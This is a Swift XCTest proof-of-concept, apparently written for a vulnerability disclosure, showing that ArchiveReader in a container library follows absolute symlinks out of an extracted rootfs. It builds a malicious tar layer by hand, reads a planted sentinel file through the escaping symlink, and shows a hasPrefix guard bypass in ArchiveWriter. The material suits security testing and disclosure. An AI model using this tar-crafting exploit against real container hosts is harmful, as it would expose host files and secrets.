// PoC: OE1104408021505 — ArchiveReader Symlink Containment Bypass
// CWE-61 (UNIX Symbolic Link Following) + CWE-22 (Path Traversal)
//
// Demonstrates:
//   1. ArchiveWriter guard is broken: FilePath.appending(absoluteString) concatenates
//      rather than replacing, so "/etc/shadow" becomes "<rootfs>/etc/shadow",
//      passing the hasPrefix guard with an absolute target.
//   2. ArchiveReader has NO guard at all: symlinkat() is called unconditionally,
//      allowing absolute symlink targets to escape the rootfs entirely.

import XCTest
import Foundation
import ContainerizationOCI
import SystemPackage

final class ArchiveSymlinkEscapeTest: XCTestCase {

    // MARK: – helpers

    private func makeRootfs() throws -> URL {
        let tmp = FileManager.default.temporaryDirectory
        let rootfs = tmp.appendingPathComponent("poc_rootfs_\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: rootfs, withIntermediateDirectories: true)
        return rootfs
    }

    private func writeSentinel() throws -> URL {
        let sentinel = URL(fileURLWithPath: "/tmp/poc_host_secret.txt")
        let content = "HOST_SECRET: SSH_PRIVATE_KEY=AAAAB3NzaC1yc2EAAAA_PROOF_OF_READ_OE1104408021505\n"
        try content.write(to: sentinel, atomically: true, encoding: .utf8)
        return sentinel
    }

    // Build a minimal OCI tar layer containing one symlink entry whose target is
    // the absolute path /tmp/poc_host_secret.txt.
    private func buildMaliciousTar(at url: URL) throws {
        // Write a POSIX tar manually so we control the linkname field exactly.
        // Format: 512-byte header + no data block for a symlink.
        var header = [UInt8](repeating: 0, count: 512)

        func writeField(_ value: String, offset: Int, length: Int) {
            let bytes = Array(value.utf8.prefix(length))
            for (i, b) in bytes.enumerated() { header[offset + i] = b }
        }

        func writeOctal(_ value: Int, offset: Int, length: Int) {
            let s = String(format: "%0\(length - 1)o", value) + " "
            writeField(s, offset: offset, length: length)
        }

        let name = "etc/hostname"          // path inside rootfs
        let linkname = "/tmp/poc_host_secret.txt"  // ABSOLUTE target — escapes rootfs

        writeField(name,     offset: 0,   length: 100) // name
        writeField("0000777", offset: 100, length: 8)   // mode
        writeField("0001750", offset: 108, length: 8)   // uid
        writeField("0001750", offset: 116, length: 8)   // gid
        writeOctal(0,         offset: 124, length: 12)  // size (0 for symlink)
        writeOctal(Int(Date().timeIntervalSince1970), offset: 136, length: 12) // mtime
        header[156] = UInt8(ascii: "2")                 // typeflag '2' = symlink
        writeField(linkname, offset: 157, length: 100)  // linkname
        writeField("ustar  ", offset: 257, length: 8)   // magic

        // Compute checksum
        var sum = header.map { Int($0) }.reduce(0, +)
        // The 8 checksum bytes themselves count as spaces (0x20) in the sum
        sum += 8 * 0x20 - header[148...155].map { Int($0) }.reduce(0, +)
        writeField(String(format: "%06o\0 ", sum), offset: 148, length: 8)

        // 512-byte EOF block × 2
        var tarData = Data(header) + Data([UInt8](repeating: 0, count: 1024))
        try tarData.write(to: url)
    }

    // MARK: – test

    func testArchiveReaderSymlinkEscapesRootfs() throws {
        // ── Step 0: write sentinel on host ──────────────────────────────────
        let sentinel = try writeSentinel()
        let sentinelContent = try String(contentsOf: sentinel, encoding: .utf8)
        XCTAssertTrue(sentinelContent.contains("HOST_SECRET"), "Sentinel write failed")
        print("[poc] Sentinel written: \(sentinel.path)")

        // ── Step 1: build malicious tar layer ───────────────────────────────
        let tarURL = FileManager.default.temporaryDirectory
            .appendingPathComponent("evil_layer_\(UUID().uuidString).tar")
        try buildMaliciousTar(at: tarURL)
        print("[poc] Evil tar written: \(tarURL.path)")

        // ── Step 2: create isolated rootfs ──────────────────────────────────
        let rootfs = try makeRootfs()
        print("[poc] Rootfs: \(rootfs.path)")
        defer { try? FileManager.default.removeItem(at: rootfs) }

        // ── Step 3: call real ArchiveReader.extractContents() ───────────────
        //    This is the vulnerable code path: ArchiveReader.swift lines 369-382
        //    calls symlinkat(targetPath.string, fd.rawValue, lastComponent.string)
        //    with no containment check on targetPath.
        let reader = ArchiveReader()
        do {
            try reader.extractContents(
                of: FilePath(tarURL.path),
                to: FilePath(rootfs.path)
            )
            print("[poc] extractContents returned (no throw)")
        } catch {
            // Some errors are non-fatal (e.g. permission on existing dirs); check
            // if the symlink was still created before deciding.
            print("[poc] extractContents threw: \(error) — checking symlink anyway")
        }

        // ── Step 4: check if symlink escaped rootfs ──────────────────────────
        let symlinkPath = rootfs.appendingPathComponent("etc/hostname")
        var isSymlink = false
        if let attrs = try? FileManager.default.attributesOfItem(atPath: symlinkPath.path) {
            isSymlink = (attrs[.type] as? FileAttributeType) == .typeSymbolicLink
        }

        if isSymlink {
            let target = try FileManager.default.destinationOfSymbolicLink(
                atPath: symlinkPath.path)
            print("[poc] Symlink created: \(symlinkPath.path) → \(target)")

            let escapedTarget = !target.hasPrefix(rootfs.path)
            XCTAssertTrue(
                escapedTarget,
                "Symlink target \(target) should be OUTSIDE rootfs \(rootfs.path)"
            )

            // ── Step 5: read host file through the symlink ───────────────────
            if let leaked = try? String(contentsOfFile: symlinkPath.path, encoding: .utf8) {
                print("[poc] *** HOST FILE READ VIA SYMLINK ***")
                print("[poc] Leaked: \(leaked.trimmingCharacters(in: .whitespacesAndNewlines))")
                XCTAssertTrue(
                    leaked.contains("HOST_SECRET"),
                    "CONTAINMENT BROKEN: host sentinel read through rootfs symlink"
                )
                print("[poc] RESULT: VULNERABILITY CONFIRMED — ArchiveReader created absolute symlink, host file read")
            } else {
                // symlink exists and escapes rootfs; can't read because of sandbox perms
                print("[poc] Symlink escapes rootfs (target=\(target)) but read blocked by sandbox")
                print("[poc] RESULT: VULNERABILITY CONFIRMED — ArchiveReader created absolute symlink outside rootfs")
                // Still a confirmed escape — the symlink itself is the proof
            }
        } else {
            XCTFail("Symlink was not created at \(symlinkPath.path) — test setup or API mismatch")
        }

        // ── Step 6: prove ArchiveWriter guard is also bypassed ───────────────
        //    FilePath.appending(String) concatenates a leading "/" instead of
        //    treating it as an absolute path (POSIX semantics would replace).
        //    So "/tmp/poc_host_secret.txt" becomes "<rootfs>/tmp/poc_host_secret.txt",
        //    which starts with <rootfs>, so the hasPrefix guard passes!
        let rootfsPath = FilePath(rootfs.path)
        let subDir     = rootfsPath.appending("sub")
        let absTarget  = FilePath("/tmp/poc_host_secret.txt")
        let resolved   = subDir.appending(absTarget.string)

        let guardPasses = resolved.string.hasPrefix(rootfs.path)
        print("[poc] ArchiveWriter guard: resolved=\(resolved), hasPrefix=\(guardPasses)")
        XCTAssertTrue(
            guardPasses,
            "Expected Writer guard to be BYPASSED (passes even for absolute target)"
        )
        print("[poc] ArchiveWriter guard bypassed: absolute target passes hasPrefix check")
        print("[poc] ASYMMETRY PROOF: Writer guard broken + Reader guard absent = full escape")
    }
}
